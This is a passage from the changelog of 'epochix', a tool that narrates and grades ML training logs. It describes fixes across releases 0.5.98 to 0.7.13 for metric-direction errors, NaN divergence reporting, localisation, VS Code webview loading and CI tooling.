  `tests/fixtures/corpus_truth.json` the Python pipeline is held to.

`tests/integration/test_log_corpus_truth.py` drives all 38 logs through the
pipeline against reviewed expectations — including the epoch each story's
metric starts at — and fails for a log without one.

---

## [0.7.13] — 2026-09-24

### Fixed — invented milestones

- **"Crossed 25%, 50%, 75% and 90%" at epoch 1 for a loss of 1.2.** The
  milestone tracker took its direction from the task, not the metric the run is
  graded on, so a custom run graded on `val_loss` — and every FID — was read
  higher-is-better. A loss climbing from 0.5 to 1.3 "crossed 90%" on the way
  up, and "best so far" tracked the worst value. Percentage milestones now fire
  only for metrics that are fractions (accuracy, IoU, mAP…) logged on a 0–1
  scale.
- **"Biggest single-epoch improvement" reported the biggest move either way**,
  so a run's worst deterioration was celebrated. It is now the largest step in
  the right direction, and a run that never improved claims none.

### Fixed — a validation metric filed as a training metric

- **Python:** `validation_accuracy`, `validation_f1`, `test_l1`, `val_mae_cm` and
  `val_error_rate` lost their split and were graded as training metrics — the
  numbers that keep improving while a model overfits. A held-out prefix now
  keeps its split whenever the metric has one.
- **VS Code extension:** its hand-ported name tables had drifted from Python's —
  170 of 319 names canonicalised differently. `valid_loss` and `eval_loss` were
  read as TRAINING loss, and a Keras regression's `mae` and `val_mae` merged into
  one series. The tables are now generated from the Python source
  (`make gen-ts-tables`), and a golden file of Python's answers for 375 names is
  replayed by the extension's tests, so they cannot drift silently again.

### Fixed — W&B offline import

- **`epochix import-wandb <dir>` failed on every current wandb.** wandb 0.30
  moved its writer to Go and deleted the Python reader the importer used, and
  the importer then told people who had wandb installed to install it. The
  `.wandb` file's framing is now read directly (the format is small and stable);
  only wandb's protobuf definitions are still used. A run that is still being
  written is read up to its last whole record, and corruption is an error
  rather than a guess. None of this was caught because no CI job installed
  wandb — see below.

### Fixed — VS Code extension settings that did nothing

- **`epochix.theme`** was ignored: the panel had its own resolver that only
  followed VS Code. "light" and "dark" now apply, and changing the setting
  updates an open dashboard.
- **`epochix.taskHint`** never reached an engine, and task detection would have
  overwritten it anyway. A pinned task is now kept, and is sent to the sidecar
  when a run is saved there. `segmentation` and `generative` can be pinned too.
- **`epochix.llmFallback`** was read and never used; the extension has no LLM
  path. It is marked deprecated, with a message saying so.
- **Saving a log to the sidecar recorded its last epoch twice.** The "run
  finished" marker was sent as an extra copy of the final metric on a new seq,
  which the server stored as a real measurement.

### Fixed — stories in the language you chose

- **The VS Code extension told every story in English**, whatever
  `epochix.locale` said: its engine carried its own English-only copy of the
  templates. They are now generated from the Python engine's templates in
  every locale (en, fa, fr), so the two engines tell the same stories.
- **Runs saved through the sidecar were narrated in English too** — the
  extension never sent the locale when it created the run there.
- **Warnings and milestones were English in every locale**, in both engines.
  They now come from one translated catalogue (`story_engine/messages.py`).
- **"validation MAE" appeared mid-sentence in French and Farsi stories.** The
  split word is now in the story's own language and word order ("MAE de
  validation").
- **A rising R² was narrated as "Error falls steadily"** in both engines: the
  regression templates describe an error, and R² is regression's first-choice
  metric. Those templates are now used only for error metrics.
- The extension now reports a single result with no epoch (a script that fits
  once and prints a score) as a result, as Python does, instead of narrating
  it as the first epoch of a training run.

### Fixed — dashboard localisation

- The epoch label, phase names, connection status and task names were English
  in every locale, while `fa.json` and `fr.json` held translations no code read
  (40 of 60 keys were dead). They are now read at runtime; the unused keys are
  gone, and a test fails on any key that is missing, unused, or absent from a
  locale.
- Timeline cards from the extension's own engine were headed with raw
  identifiers ("grade_transition"). Every milestone kind either engine emits
  now has a title in every locale.
- The phase badge and the phase journey drew different icons for "mastering".

### CI

- The integrations job now also runs the tests that need torch, numpy, wandb or
  pypdfium2 — activation capture, architecture capture, the accelerator report,
  the W&B offline import and the PDF render check. They skipped everywhere
  before, and the job fails if any of them skips.

### Performance

- **The universal parser is 1.5x faster** (16.7k to 25k lines/sec on CI), with
  byte-identical output over 644,355 lines from every log in the repository.
  Each of its patterns was scanning a line twice. The parser benchmark had
  never run until now; it has per-parser targets, and the universal parser's
  gap to 50k is recorded in ROADMAP.md rather than hidden.

### Removed

- `scripts/_gen_templates.py` and `scripts/_gen_i18n_templates.py`: one-shot
  generators for narrative templates that have since been corrected by hand.
  Running either would have overwritten 30 template files and reverted those
  fixes.

---

## [0.7.12] — 2026-09-24

### Fixed — the VS Code extension's own engine

The extension ships a TypeScript copy of the story engine, used by everyone who
has not installed the Python package. AGENTS.md warns that the two copies drift;
this one had drifted a long way. Driven through the log shapes that exposed
Python bugs in 0.7.7 and 0.7.8, it:

- **Told no story at all for six of nine common log shapes** — a plain
  `loss` / `val_loss` log (the most common thing a training script prints), a
  YOLO `box_loss` / `cls_loss` log, an XGBoost log, a ROUGE log and a run that
  went to NaN. Metrics it did not recognise defaulted the task to
  "classification", which then waited for a `val_accuracy` that was never
  logged. Unrecognised runs are now a neutral task narrated by the metric they
  actually logged, graded on how far it improved.
- **Graded every metric on accuracy bands, higher-is-better.** A loss has no
  absolute scale, and FID, log loss, l2 and EER-style errors are lower-is-better.
  The per-metric direction table, grading on improvement, and "incomplete" for a
  single reading are ported from the Python engine.
- **Named metrics the run never logged:** a log loss would have read as
  "Accuracy", Dice as IoU, a rising R² as "Error has dropped". Wording written for
  one metric is now used only for that metric.
- **Said "Patterns are starting to click" as validation accuracy fell from 0.79
  to 0.60.** It had no past-peak, stalled or diverged wording at all; the Python
  versions are ported, including "stalled means flat, never fallen".
- **Warned "plateau" on a steadily falling loss** — its only check was "no value
  went up" — and announced every grade change, including a fall to F, as "Grade
  improved". Overfitting and divergence warnings are ported too.
- **Graded XGBoost on its TRAINING loss.** The universal parser read
  `train-logloss` and `valid-logloss` as one key and kept the first. Python's
  boosting parser (XGBoost, LightGBM, CatBoost) is ported, so validation is what
  gets graded and the boosting round is the x-axis.
- **Pinned any log without `Epoch x/N` in its first phase forever** ("the model
  is processing its first examples at epoch 55"). With no known total, progress
  is now the fraction of achievable improvement, as in Python.

### Fixed — the Python engine

- **Every FID-graded run got A+, improving or worsening.** There are no generative
  grading bands, so FID fell through to the classification bands,
  higher-is-better: every FID above 0.95 is "A+". FID's scale depends on the
  dataset and feature extractor, so it is graded on improvement instead.
- **A live run that went to NaN showed no divergence until it exited.** 0.7.8
  reported it only from the end-of-stream step, and a live run has no end — a
  diverged one can print `nan` for hours. It is reported on the NaN line itself,
  using that line's own sequence number: any other would collide with the
  `(run_id, seq)` primary key, where the store's `on_conflict_do_nothing` would
  drop the frame silently.

---

## [0.7.11] — 2026-09-23

### Fixed

- **The VS Code extension's standalone mode shipped a blank panel in 0.7.5
  through 0.7.10.** This was a regression introduced in 0.7.5, by a change
  that claimed to fix the very thing it broke.

  Standalone mode is what runs for anyone who has not installed the Python
  package, and what the extension falls back to when the sidecar dies. It reads
  `webview-dist/index.html` and rewrites the script and stylesheet paths to
  webview URIs, because a webview cannot fetch a relative path off disk. What
  ships there is the output of `build:webview`: a single nonce'd `./main.js`
  and `./main.css`, by design, since the webview CSP admits exactly one script.
  The rewrite up to 0.7.4 matched `./main.js` and worked.

  0.7.5 replaced it with a pattern that could not match a leading `./`, on the
  reasoning that "this build has never emitted main.js". That was true only of
  the *server* bundle — and CI, and the local vendoring script, were copying the
  server bundle into `webview-dist` before running the extension tests. So the
  tests validated an artifact that never ships and passed, while `vsce package`
  rebuilt the real one and every release went out with an unrewritten
  `src="./main.js"` that 404s against the webview origin. Confirmed by
  unpacking the published 0.7.4 and 0.7.10 `.vsix` files and running each
  release's own rewrite against its own shipped HTML.

  The rewrite now accepts `./x`, `/x` and bare `x`. More importantly, CI and
  `scripts/update-vendored-frontend.sh` build the webview with
  `npm run build:webview`, exactly as the release does; a new test fails loudly
  if `webview-dist` holds anything other than that single-script build; and CI
  now runs `vsce package` and checks the `.vsix` it produces. Put the 0.7.10
  regex back and the suite fails with `./main.js` and `./main.css` "never
  rewritten" — the exact symptom that shipped.

### Changed

- **The release publishes with locked tools.** The Marketplace and Open VSX jobs
  ran `npm install -g @vscode/vsce` and `npm install -g ovsx` — whatever was
  newest on release day. Both shipped new versions after 0.7.10 (vsce 4.0.0,
  ovsx 1.2.0) that declare `engines: node >= 22`, while the release ran Node 20.
  Tested: both still run on 20 today, so 0.7.11 would not have failed — but it
  would have been the first thing to execute them, untested. `ovsx` is now a
  devDependency like `vsce`, the publish jobs use the lockfile, and Dependabot
  proposes the bumps where CI can see them.

- **Node 22 across every workflow.** Node 20 reached end of life in April 2026
  and both publish tools now require 22. The extension is unaffected: its
  bundle targets `node18` in `esbuild.config.mjs` regardless of what builds it.

- **`make bump` also sets `epochix-vscode/package-lock.json`,** which records the
  extension's own version and sat at 0.5.76 through every release up to 0.7.10.
  The drift test checks it.

- **Dependabot groups `vitest` and `@vitest/*`.** It opened the vitest 4 -> 5
  major as two PRs (#44, #45); coverage-v8 declares a peer dependency on the
  same vitest major, so each failed `npm ci` with ERESOLVE and neither could
  ever pass alone. Landed together in #46 after confirming the same 13 test
  files and 147 tests run under vitest 5.

---

## [0.7.10] — 2026-09-04

### Fixed

- **Every dashboard bug report arrived unlabelled.** The report button asked
  GitHub for a `correctness` label that did not exist in the repository, and
  GitHub silently drops unknown labels from an `/issues/new?labels=` link — no
  error, on either side. The extension's own report command asks for `bug` and
  labelled fine, so exactly one of the two paths worked, and the broken one was
  the one users reach from the dashboard.

  Found while triaging [#35], which came in with no label on it. Reports now
  carry `bug,correctness` from a single shared constant, so the two call sites
  cannot drift apart, and a report stays triageable even if the custom label is
  renamed or deleted again — `bug` is one GitHub creates with every repository.

[#35]: https://github.com/Epochix-dev/epochix/issues/35

---

## [0.7.9] — 2026-09-03

### Fixed

- **A bug report could not say which version it came from.** The dashboard's
  "report a problem" button asked the running server for a version — and only
  one of the three surfaces has a server. A VS Code webview in standalone mode
  and a standalone HTML export both failed that request and filed
  `epochix (unavailable)`, which is the first thing you need in order to tell
  whether a report is already fixed.

  Found because a real report arrived that way ([#35]), from a VS Code webview,
  naming no version at all. An export now carries the version that wrote it
  (`epochix_version` in the embedded payload) and the extension publishes its
  own to the webview, so a report says e.g. `0.7.9 (html export)` or
  `0.7.9 (vs code extension)` and names which surface it came from.

- **`epochs 0` in a report was ambiguous** — it could mean no run was ever
  opened, or a run that produced nothing, which are different bugs. Reports now
  carry a `run loaded` line.

[#35]: https://github.com/Epochix-dev/epochix/issues/35

---

## [0.7.8] — 2026-09-02

### Fixed

- **A run whose loss became NaN was reported as a healthy run.** `loss: nan` is
  the plainest failure signal a training log has, and it was invisible end to
  end: a model that diverged at epoch 4 was reported as **Grade: B+**, *"the
  model makes steady progress"*, with no warning and a story that simply
  stopped at epoch 3.

  Two silent layers. The parsers' shared number pattern requires a digit, so
  the token `nan` matched nothing and no metric was produced for those lines.
  And `MetricEvent.value` is a `FiniteFloat` — deliberately, since that is what
  keeps `--json` and the embedded HTML run data valid, `NaN` being illegal JSON
  — so even a non-finite reading would have been dropped by `normalize()` inside
  a bare `except ValueError: continue`. The engine has had the vocabulary for
  this all along (`impossible_reason` answers "is not a number (NaN) — usually
  a diverged loss"); none of it was reachable from a parsed log.

  The pipeline now recognises an explicit `key: nan` / `key=inf` assignment on
  the raw line and reports it to the engine, which closes the run with a
  divergence frame: grade F, a warning, and a narrative naming the epoch it
  broke at and the last usable reading. The sentinel is deliberately *not* part
  of the shared number pattern — that one feeds bare `key value` matching, so
  teaching it `nan`/`inf` would read words out of ordinary prose
  (`Namespace(infer=True)`, `info:`, "inf batches") and invent metrics that were
  never logged. It requires a `:` or `=`, which prose does not have.

  The frame carries the last *real* epoch and value. Dating it to the NaN epoch
  would assert a measurement that does not exist and draw a flat segment on the
  chart to prove it.

- **A stale grade card sat beside the new one.** The dashboard rendered
  metaphor cards under `if (frame?.metaphor_cards?.length)`, so a frame with an
  empty list skipped the block and left the previous frame's cards in the DOM.
  The diverged run above showed "Grade B+" next to the "Grade F" the same
  screen had just given it. An empty list now clears the container, and the
  divergence frame carries its own cards.

---

## [0.7.7] — 2026-09-02

An audit of the week's changes, run by putting eight real log shapes through
every export and reading what came out. Everything below was a statement the
data did not support.

### Fixed

- **A log loss was narrated as an accuracy.** XGBoost prints its objective and
  nothing else, so the task is classification and the primary metric is
  ``val_log_loss`` — and the classification templates say "Accuracy
  {value_pct}". A log loss of 0.418 was reported as *"At 41.8%, it understands
  the task."*

  The same fault ran through five more template sets: a segmentation run
  logging ``Dice`` was narrated "IoU 0.8900" (different metrics, Dice is always
  larger), and a summariser logging ROUGE was told *"Perplexity falls to
  0.5000"* while its ROUGE was **rising**. Prose with a directional verb cannot
  be repaired by substituting a name, so a task whose templates name a metric
  the run never logged now tells its story with the metric-neutral set.

- **Three metrics were graded backwards.** ``rouge``, ``TAR`` and ``fid``
  matched no direction hint and inherited their task's default: ROUGE and TAR
  are higher-is-better under a lower-is-better default, FID is a distance under
  a higher-is-better one. A summariser whose ROUGE climbed 0.23 → 0.50 was
  graded **F** and told it was *"past its best ... stopping earlier would have
  been better"*. FID is the first preferred key for generative runs, so the
  standard metric of that whole task type was inverted.

- **Eight metric names could classify a run and then produce no story.** A
  YOLO log of ``box_loss``/``cls_loss`` — what YOLO prints every epoch, long
  before mAP is first computed — was detected as a detection run and then had
  no readable metric: no frames, no grade, no summary, printed as "Grade: N/A"
  with exit code 0. Also ``FAR``, ``TAR_at_FAR_0_001``, ``kappa``, ``MedAE``,
  ``RMSLE`` and ``explained_variance``. A key good enough to detect a task is
  now always good enough to narrate it, and a test enforces that.

- **"Below the best" was false for every loss.** *"Epoch 20: 1.7300, below the
  best of 0.6878"* — 1.73 is not below 0.6878. For a loss the current value is
  worse by being larger. The variant is picked by a hash of the run id, so
  about a third of past-peak loss runs got it. Now "worse than", true in both
  directions.

- **A diverging run reported nothing.** Divergence was only detected as a
  single 10x jump between consecutive epochs or a NaN, so a loss growing 2.6x
  *every* epoch — 3.59 to 2881, an 800-fold rise — tripped neither. The NaN
  branch could not cover it either: the parser's number pattern requires a
  digit, so a literal ``loss: nan`` is never read and never reaches the
  detector. Divergence is now measured against the best loss seen.

  ``WarningDetector`` had **no tests at all**; nothing rendered its output
  until 0.7.5, so it could have been silently broken throughout. It has 13 now,
  including that a healthy run trips none of them.

- **Past-peak diagnosed a cause it could not know.** The diverging run above
  was told *"That is usually overfitting rather than progress"* — on the same
  screen as a divergence warning telling it to lower the learning rate.
  Overfitting and divergence need different fixes. The overfit warning names
  that cause when it has the evidence (validation loss rising while training
  loss falls); the narrative now reports what the numbers show.

---

## [0.7.6] — 2026-09-02

### Fixed

- **An overfitting run was told it was "not learning yet".** A model whose
  validation accuracy fell from 0.79 to 0.60 — a textbook overfit, and one the
  dashboard was flagging as such in the warning strip directly above — was
  narrated *"the metric has barely moved ... the model is not learning yet
  — check the learning rate first, then the data pipeline."*

  The stalled check runs before the past-peak check and tests whether the
  fraction of achievable improvement realised is under 3%. A run that got
  *worse* scores at or below zero, so it cleared that bar exactly as a flat run
  does and claimed the narrative first. A 24% decline is not "barely moved",
  and the advice that followed sent the reader after a setup bug that was not
  there. Stalled now means flat; a metric that has slipped from its best is
  reported as past its peak, with both real numbers.

---

## [0.7.5] — 2026-09-02

### Fixed

- **The dashboard never showed a single warning.** The engine detects
  overfitting, plateaus, divergence and learning-rate drops; the server sent
  them; the browser stored them in `store.warnings` — and nothing on the page
  ever read that field. A run that was visibly memorising its training set
  said so in the API payload and nowhere a person would look. There is a
  warning strip above the overview now.

  Two distinct faults, both needed: no component rendered the list, *and*
  warnings were only collected from the live `warning` event. Warnings also
  ride on each frame, which is the only path a finished run or an HTML export
  has — so opening a completed overfitting run showed nothing even once the
  strip existed.

- **The extension's standalone dashboard loaded no code at all.** Without the
  Python sidecar the panel renders the vendored bundle itself, rewriting the
  built asset paths to webview URIs first — a webview cannot fetch a
  root-absolute path off disk. The rewrite looked for `main.js` and
  `main.css`, names this Vite build has never emitted: it emits content-hashed
  `assets/index-<hash>.js`. So it matched nothing, silently, and the panel
  kept `src="/assets/index-<hash>.js"` — no script, no stylesheet, blank
  panel. It matches the shape of the name now, not a fixed string.

  This is the path a user who has not installed the Python package takes, and
  the one `_degradeToStandalone` falls back to when the sidecar dies mid-run.

- The dashboard's root-relative home links (`href="/"`) are neutralised in the
  webview, where there is no server at `/` and VS Code blocks the navigation
  they attempt.

### Removed

- `ImprovementWaterfall` and `ParticleField` (211 lines) had no importer.
  One was referenced solely in a comment.

- `resolveAsset` in the extension had no callers.

- The extension no longer ships every webview bundle twice. Vendoring copied
  `assets/` and then copied its contents to the root as well, for the
  `main.js` rewrite that never worked; nothing consumed the duplicates.
  `webview-dist/` halves.

---

## [0.7.4] — 2026-09-02

### Fixed

- **A GridSearchCV run charted nothing.** Its score canonicalises to `custom`,
  which belonged to no chart group — so the only number the search produced
  never reached a curve, on a page titled *How the run moved*. It has its own
  panel now, on its own axis, because it shares a scale with nothing else.

- **A deep model was truncated in the layer table.** It listed layers to the
  page edge and stopped, reporting the remainder as "(+N more)". A 60-layer
  model now continues onto further pages and lists every layer.

### Changed

- **Dependabot groups the `codeql-action` sub-actions.** They must all run at
  the same version: bumping `analyze` to 4.37.9 while `autobuild` sat at 4.37.4
  failed with *"Loaded a configuration file for version '4.37.9', but running
  version '4.37.4'"*. Dependabot opened init, autobuild and analyze as three
  separate PRs, and merging them one at a time left main red in between. They
  travel as one PR now, and the remaining action bumps are grouped too.

- Workflow action versions: `setup-uv` 9.0.0 → 10.0.1, `codeql-action` 4.37.4 →
  4.37.9 (all three sub-actions), `action-gh-release` 3.0.2 → 3.0.3.

## [0.7.3] — 2026-09-02

### Added

- **A final-metrics table instead of a bare list.** It printed four numbers with
  nothing to compare them against. Every series now shows its final value, its
  best and the epoch that happened on, and how far it moved — with *best*
  meaning lowest for a loss and highest for an accuracy, so the worst epoch is
  never labelled the best one. A single reading shows no change at all, because
  one measurement has not changed by zero.

- **The skill bars and the model reach the document.** The engine scores four
  dimensions for every frame and the log's model summary is parsed into real
  layers; neither had ever left the dashboard. The layer table lists name, type,
  parameters and what each layer does, with a parameter total counted over
  *every* layer — a model longer than the page stops being listed and says
  "(+N more)" rather than quietly understating itself.

- **Phase pages cover their span.** A phase page showed the first frame of the
  phase and nothing else: four lines, with no sign that one phase lasted four
  epochs and another six. Each now states the epochs it covered and what the
  primary metric did across them (`0.4567 -> 0.6234 (+0.1667)`).

All of it localised, and all of it in the three languages the project ships.

## [0.7.2] — 2026-09-01

### Fixed

- **A standalone HTML export ignored the run's language.** The locale was read
  from `?locale=` or `localStorage` and nowhere else — and a file opened from
  disk has neither, so *every* export fell back to English. A Farsi report
  rendered with `lang="en"`, left-to-right, and all 21 UI labels in English
  ("Overview", "Explain", "Network"), with only the stored narratives in Farsi.
  The run data embedded in that same file said `"locale": "fa"` the whole time.

  The page now reads the locale the run recorded. An explicit `?locale=` still
  wins, so a reader can override, and it is preferred over a stale
  `localStorage` value left by a different run.

  Verified in a real browser rather than by reading the markup: a Farsi export
  now reports `lang="fa"`, `dir="rtl"` and Farsi navigation, and a French one
  `lang="fr"`, ltr, French navigation.

  This also made 0.7.1's PDF fallback note half untrue — it tells the reader
  that "the HTML and Markdown exports can" show their language, which was only
  true of Markdown.

## [0.7.1] — 2026-09-01

**0.7.0 shipped with a broken `epochix demo`.** Upgrade past it.

### Fixed

- **`epochix demo` was broken by the new `--locale` flag.** `demo` calls the
  `run` command as a plain Python function, so any parameter it does not pass
  explicitly arrives as Typer's `OptionInfo` *descriptor* rather than the
  default value — the new validation then rejected
  `<typer.models.OptionInfo object>` and the headline onboarding command failed
  outright. Every argument is passed explicitly now, and `demo` gained its own
  `--locale`.

- **CLI subprocess tests were exercising the installed package, not the working
  tree.** `pythonpath = ["src"]` applies to pytest's own imports; a subprocess
  resolves `epochix` from site-packages. A broken `epochix demo` passed locally
  and failed in CI, which has no stale install to fall back on. Those tests now
  point the child at `src/`.

- The published-prose scanner did not cover **ROADMAP.md**, which renders on
  GitHub like every other file it does check.

- **`epochix demo` failed the same way when called as a function.** Fixing the
  call site was not enough: the e2e suite invokes `cmd_demo()` directly, so
  `demo`'s *own* `locale` parameter was an `OptionInfo` too. Typer fills
  defaults at invocation, so any command called as a plain function gets
  descriptors for everything omitted. Both commands now unwrap them.

## [0.7.0] — 2026-09-01

### Added

- **`epochix --locale en|fa|fr`.** The Farsi and French narratives have existed
  since early on, and the CLI — the primary interface — had **no way to ask for
  them**. Only the SDK and the server API could. An unknown locale is refused
  with the list of available ones rather than silently narrating in English.

- **The locale is recorded on the run**, so everything downstream knows what
  language the story was told in. Nothing stored it before, which is why no
  export could be written in the right language even in principle.

- **Exports are localised.** `build_markdown` and `build_pdf` now read the run's
  locale. A Farsi run's Markdown report is Farsi throughout — headings, table
  columns, field labels — where before its sentences were Farsi and every
  heading around them English.

  New `epochix.i18n` module holds the strings, with full key parity across the
  three locales enforced by a test. An unknown locale falls back to English and
  an unknown key returns itself, so a partial translation degrades instead of
  crashing an export.

### Fixed

- **The PDF no longer produces an unreadable Farsi document.** Its core fonts
  are Latin-1, so localising it turned every heading, label and narrative into
  question marks — worse than English, because even the structure stopped being
  navigable. It now detects an undrawable locale, keeps English chrome so the
  document still works, and states on the cover that the fonts cannot draw the
  run's language and that HTML and Markdown can. Zero question marks in a Farsi
  export, down from the entire document.

- **The source-security rule now understands Persian.** It banned every Unicode
  format character on the grounds that code has no legitimate use for one —
  true of code, false of Persian text: `دوره‌ها` needs a ZERO WIDTH NON-JOINER
  or its letters join and the word is misspelled. The ban is now enforced on
  code and relaxed only for that joiner and ZWJ inside string literals. Bidi
  overrides and isolates stay banned everywhere, literals included — verified
  by planting a U+202E inside a string literal and confirming it is still
  caught.

## [0.6.6] — 2026-09-01

### Fixed

- **A non-Latin run name no longer renders as `??????`.** fpdf2's core fonts
  are Latin-1, so a Farsi or Japanese title came out as replacement characters
  — which reads as corruption rather than a limitation. The cover now keeps
  whatever survives (`آزمایش mixed 実験` keeps `mixed`, `café résumé` keeps
  itself) and falls back to the run id when nothing legible does, because a
  real identifier beats a row of question marks.

- **The true name now travels in the PDF metadata.** It is UTF-16 and needs no
  embedded font, so the viewer's title bar and the file properties show
  `آزمایش 実験 café` correctly whatever the page itself can draw. Costs nothing.

- **Truncating a long name crashed the export.** The truncation marker was
  `U+2026`, which is outside Latin-1, so fpdf2 raised
  `FPDFUnicodeEncodingException` on every name over 56 characters — a crash
  introduced by the truncation added one release earlier. ASCII dots now.

### Changed

- Recorded the **Unicode font decision** in ROADMAP.md rather than leaving it
  open: embedding is rejected for now on measured grounds — DejaVuSans does not
  cover Arabic and so would not help the locale this project ships, Farsi also
  needs `uharfbuzz` for shaping (a new runtime dependency against the
  one-installer promise), and CJK is ~10 MB against a 3.2 MB dependency.
- Added an **Internationalisation** audit to ROADMAP.md: narratives are
  complete (54/54 template groups in en/fa/fr) and the dashboard UI is complete
  (60/60 keys), but **no exporter takes a locale**, so every report heading is
  hardcoded English regardless of the run's language.

## [0.6.5] — 2026-09-01

### Fixed

- **A long run's epoch table lost its headers.** A 40-round boosting run
  overflows one page, and the continuation opened on a bare data row: five
  unlabelled columns of numbers, with the title and column headers left behind
  on the previous sheet. Every page now carries its own header and says
  *Every epoch (continued)*.
- **A long run name ran off both edges of the cover.** Names are truncated to
  fit; a cover is a title, not the place to reproduce an arbitrary string.

Both were found by exporting all sixteen log shapes from the published wheel
and reading what came out, rather than re-running the case that was already
known to work.

## [0.6.4] — 2026-09-01

### Added

- **The PDF cover carries the evidence for its own grade.** It used to show a
  letter, a run id, a task, a date and one sentence — nothing a reader could
  check the grade against. It now states the final value, the best value and
  the epoch it happened on, how far the run has drifted since that best, the
  epoch span, and which parser read the log.

  The drift says which *way*: `since best  0.00233 worse`. The sign alone is
  ambiguous — on a log-loss, +0.002 is the model getting worse — and nobody
  should need to know a metric's direction to read their own report.

- **An "Every epoch" table.** One page per phase rendered three pages for an
  11-frame run, so eight readings were absent from the report entirely,
  including whichever one was the best. Every epoch now appears with its value,
  its change from the previous epoch, its phase and its grade, with the best
  row marked.

### Fixed

- **Runs are named after their log file.** With no `--name` every run was
  titled by its ULID, so a PDF report opened with
  `01M1CY50EAPJFA7S5DVNJH77XD` where a person expects
  `keras_image_classifier`. Fixed at the source, so the dashboard, the run list
  and every export get the name — not just the PDF.

## [0.6.3] — 2026-08-31

### Added

- **The PDF export draws the curves.** A 20-epoch run used to export five pages
  carrying four lines of text each and not one graphic — roughly 85% of every
  landscape page blank — while 44 metric events across four series sat unused
  in the store. For a product whose claim is that the *shape* of a run is the
  story, a report with no shape in it was the wrong artifact.

  There is now a **How the run moved** page: a loss panel, a quality panel and
  an error panel, each with real axis values, gridlines and a legend. Loss and
  accuracy are kept on separate axes — they share no scale, and putting them
  together flattens one against the axis and implies it never moved.

  On a gradient-boosting run this is the first time the train/validation gap is
  visible rather than described: training log-loss falls to 0.011 while
  validation flattens near 0.08, on one chart.

  Drawn with fpdf2's own line primitives, so it costs no new dependency. Runs
  with no epochs (boosting rounds, bare `iter` counters) chart against their
  real ordering; a single reading is drawn as a point rather than a segment,
  because one measurement cannot describe a direction; a run with nothing
  chartable gets no chart page at all.

### Changed

- Added **ROADMAP.md**, recording the rest of the PDF work, the dashboard's
  single-screen layout constraint (`document.scrollHeight === innerHeight`,
  measured live), three visualisation modules that appear unreachable, and the
  feature ideas worth weighing — each with what is wrong and how it was
  measured.

## [0.6.2] — 2026-08-27

### Fixed

- **Every parser was registered twice.** A published install reported **16
  parsers for the 8 that exist**, and format detection sniffed each one twice
  on every run.

  Built-ins are registered eagerly, when `epochix.parsers` imports each module
  and its `@register_parser` decorator runs — and then again by the entry-point
  loader, where those same built-ins are declared. The guard against that,
  `if instance not in _registry`, compared a freshly constructed object against
  the list; parsers define no `__eq__`, so it was an identity check against a
  brand-new object and could never match.

  Dedup is by class now, which still admits a third-party plugin that was never
  eagerly imported. Parsing results were never wrong — the best sniff score won
  either way — but `get_registry()` is public API and it was lying about its
  own contents.

### Changed

- README corrections found while auditing its claims against the code:
  **Segmentation** was missing from the task-type list (it is fully supported —
  grade bands, templates, task signals, canonical keys), so the count read 7
  where it is 8; and the Exports row omitted **animated GIF** while the Install
  section two screens above lists it.
- Two changelog dates were wrong: 0.6.1 was dated the 20th and shipped on the
  22nd, 0.5.96 was dated the 14th and shipped on the 17th. Every entry has now
  been checked against its tag.

## [0.6.1] — 2026-08-22

### Added

- **`epochix doctor` now reports the accelerator, and proves what it says.** It
  runs the real activation capturer on a two-layer model on whatever device is
  actually present, and prints the result:

  ```
  torch          2.11.0+cu128
  accelerator    cuda  NVIDIA GeForce RTX 5080 Laptop GPU
  activations    working (2 of 2 layers captured)
  ```

  On a backend nobody has verified — Apple MPS, AMD ROCm, Intel XPU — it also
  asks for that line to be reported, including when capture *fails*, which is
  the case most worth hearing about.

### Changed

- **Corrected an internal belief that activation capture is NVIDIA-only.** It
  is not. Capture uses PyTorch and Keras *forward hooks* — framework APIs, not
  CUDA ones — and there is no device gating anywhere in the SDK; a search of
  the entire source finds no reference to NVIDIA, NVML, CUDA, ROCm or Metal.
  Verified by running the capturer with every accelerator hidden: it returned
  real per-layer magnitudes, gradients and dead fractions on CPU.

  So MPS and ROCm should behave exactly as CUDA does. "Should" is the honest
  word — the path has been run on CUDA and CPU and nowhere else, and untested
  is not the same as working. The README now says precisely that, rather than
  claiming a limitation that does not exist or a support level nobody has
  checked.

## [0.6.0] — 2026-08-17

### Fixed

- **A parameter search now reports the setting it chose.** 0.5.98 stopped
  charting folds as a trend, but averaged every fold result together — and a
  `GridSearchCV` runs several *different* candidates. Those are separate
  populations, so one mean across them describes no configuration the search
  actually tried, and hides the single thing a search exists to find.

  Fold results are grouped by the parameter set printed on each row, the
  winning candidate is what reaches the chart, and `epochix check` shows every
  candidate so the choice is visible rather than asserted:

  ```
  cross-validation  (4 candidates x 3 folds)
    score      0.9567   +/- 0.01756    criterion=gini, max_depth=8  <- charted
    score      0.95     +/- 0.015      criterion=entropy, max_depth=8
    score      0.94     +/- 0.01732    criterion=gini, max_depth=3
    score      0.93     +/- 0.005      criterion=entropy, max_depth=3
  ```

  Handles `GridSearchCV` and `RandomizedSearchCV`, single and multiple varying
  parameters. `cross_val_score` prints no parameter set and is unaffected —
  it tries one configuration, so its folds are one population.

- **Multi-metric search rows leaked hyperparameters back in.** With
  `scoring=["accuracy", "f1"]` scikit-learn names each column
  (`accuracy: (test=0.923) f1: (test=0.924)`) instead of calling it `score`, so
  those rows missed the score pattern entirely and fell through to the ordinary
  `key=value` scan — which took `max_depth` from the parameter set and recorded
  `test` twice, merging two different metrics under one meaningless key.

---

## [0.5.99] — 2026-08-17

### Fixed

- **A result is no longer narrated as a stage of training.** A script that fits
  once and prints a score has no arc — training finished before the first line
  was printed — but the phase templates describe where a run sits in one. A
  finished 98.2% model was told it was *"learning to see"*, and a
  cross-validated accuracy read as though it were epoch one of something.

  These runs now report what they are:

  > Result: validation accuracy 0.9820. With one reading there is no
  > trajectory, no best epoch and no sign of overfitting to find.

  The distinction had to survive a live run's **first epoch**, which also has
  exactly one reading and genuinely *is* the start of an arc — calling that a
  finished result would be its own falsehood. What separates them is the epoch
  axis: every training loop numbers its passes and a single fit numbers
  nothing, so both conditions are required. Confirmed by removing the epoch
  half of the guard and watching a real run's opening epoch collapse into
  "measured once".

  Available in English, French and Farsi, following the same phase-independent
  template pattern as the past-peak and stalled narratives.

- `epochix check` now says so directly when every metric was measured once,
  rather than only complaining that no epoch numbers were found.

---

## [0.5.98] — 2026-08-17

### Fixed

- **Cross-validation folds are no longer charted as a trend.** Five folds were
  drawn in the order they finished, as though the model improved across them.
  Shuffle the data and the line points the other way — the slope is noise,
  rendered as signal. The printed mean was then picked up as a *sixth fold*,
  mixing a summary into the series it summarises.

  Folds are collected and reduced to their mean, which is what
